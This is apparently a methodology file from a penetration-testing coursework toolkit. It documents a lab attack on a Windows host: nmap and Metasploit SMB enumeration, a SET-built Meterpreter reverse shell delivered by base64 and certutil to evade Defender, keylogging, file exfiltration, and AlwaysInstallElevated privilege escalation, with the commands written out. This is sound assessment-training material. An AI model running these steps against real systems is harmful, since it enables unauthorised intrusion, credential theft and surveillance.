# Assessment Methodology

The assessment methodology implemented in this toolkit follows a structured ethical hacking approach aligned with industry standards (PTES, OWASP Testing Guide).

## Phases

### 1. Scanning the Target System

**Objective:** Identify the operating system, open ports, and running services.

**Tools:** `nmap -sC -A <target>`

**Key flags:**
- `-sC` — Run Nmap's default NSE scripts to gather service metadata
- `-A` — Aggressive scan: OS detection, version detection, script scanning, traceroute
- `--open` — Show only open ports

**High-risk services to look for:**

| Port | Service | Risk |
|------|---------|------|
| 135/tcp | MSRPC | Lateral movement, DCOM exploitation |
| 139/tcp | NetBIOS-SSN | Legacy SMB, information disclosure |
| 445/tcp | Microsoft-DS/SMB | EternalBlue, user enumeration, ransomware pivot |
| 3389/tcp | RDP | Brute force, BlueKeep (CVE-2019-0708) |
| 23/tcp | Telnet | Cleartext credentials |

---

### 2. Enumeration

**Objective:** Gather deeper information about users, shares, and configurations.

**Metasploit modules used in the original assessment:**

```
use auxiliary/scanner/smb/smb_version     # SMB version detection
use auxiliary/scanner/smb/smb_lookupsid  # User account enumeration via SID
use auxiliary/scanner/smb/smb_enumshares # Shared folder listing
use auxiliary/scanner/smb/smb_ms17_010  # EternalBlue vulnerability check
```

**Risk:** Anonymous SID enumeration revealed Administrator, Guest, DefaultAccount, WDAGUtilityAccount, and custom user accounts without any credentials.

---

### 3. Payload Creation

**Objective:** Evaluate whether the target can be compromised via client-side attack.

**Tool:** Social-Engineer Toolkit (SET)

```
setoolkit → Social Engineering Attacks
         → Create a Payload and Listener
         → Windows Meterpreter Reverse_TCP X64
```

**Delivery method tested:**
1. Hex encoding: `xxd -p Group3.exe > HexEncoded_file.txt`
2. Base64 encoding: `base64 Group3.exe > encoded_file.txt`
3. Transfer via HTTP: `python3 -m http.server 8000`
4. Decode on target: `certutil -decode encoded_file.txt Group3.exe`

**Defender bypass:** Base64 encoding successfully bypassed Windows Defender detection during transfer. Defender caught the payload after decoding on disk.

---

### 4. Gaining Access

**Objective:** Establish remote access and validate the attack surface.

**Result:** Meterpreter reverse TCP session established after executing `Group3.exe` under a standard user (Group3) account.

**Post-exploitation activities:**
- `whoami` — confirmed execution context
- `systeminfo` — OS version, architecture, hotfix list
- `post/multi/gather/env` — environment variables, PATH, user profile
- `screenshot` — captured live desktop
- `ls` / `download` — exfiltrated files from Documents folder (access.txt, mydata.txt, secrets.txt)
- `keyscan_start` + `keyscan_dump` — captured keystrokes including "my credit card data is 445454-..."

---

### 5. Privilege Escalation

**Objective:** Escalate from standard user to NT AUTHORITY\\SYSTEM.

**Method that succeeded:**

```
use exploit/windows/local/always_install_elevated
set SESSION <meterpreter_session>
set LHOST 192.168.1.4
set LPORT 4444
run
```

**Result:** `whoami` returned `nt authority\system`.

**Root cause:**
```
HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 0x1
HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 0x1
```

**Methods that failed:**
- `bypassuac_dotnet_profiler` — user not in Admins group
- `bypassuac_fodhelper` — user not in Admins group
- `cve_2024_35250_ks_driver` — created session but remained under Group3 account

---

### 6. Reporting

**Objective:** Document findings with evidence, impact, and prioritized remediation.

See [Findings.md](Findings.md) for the full finding list.
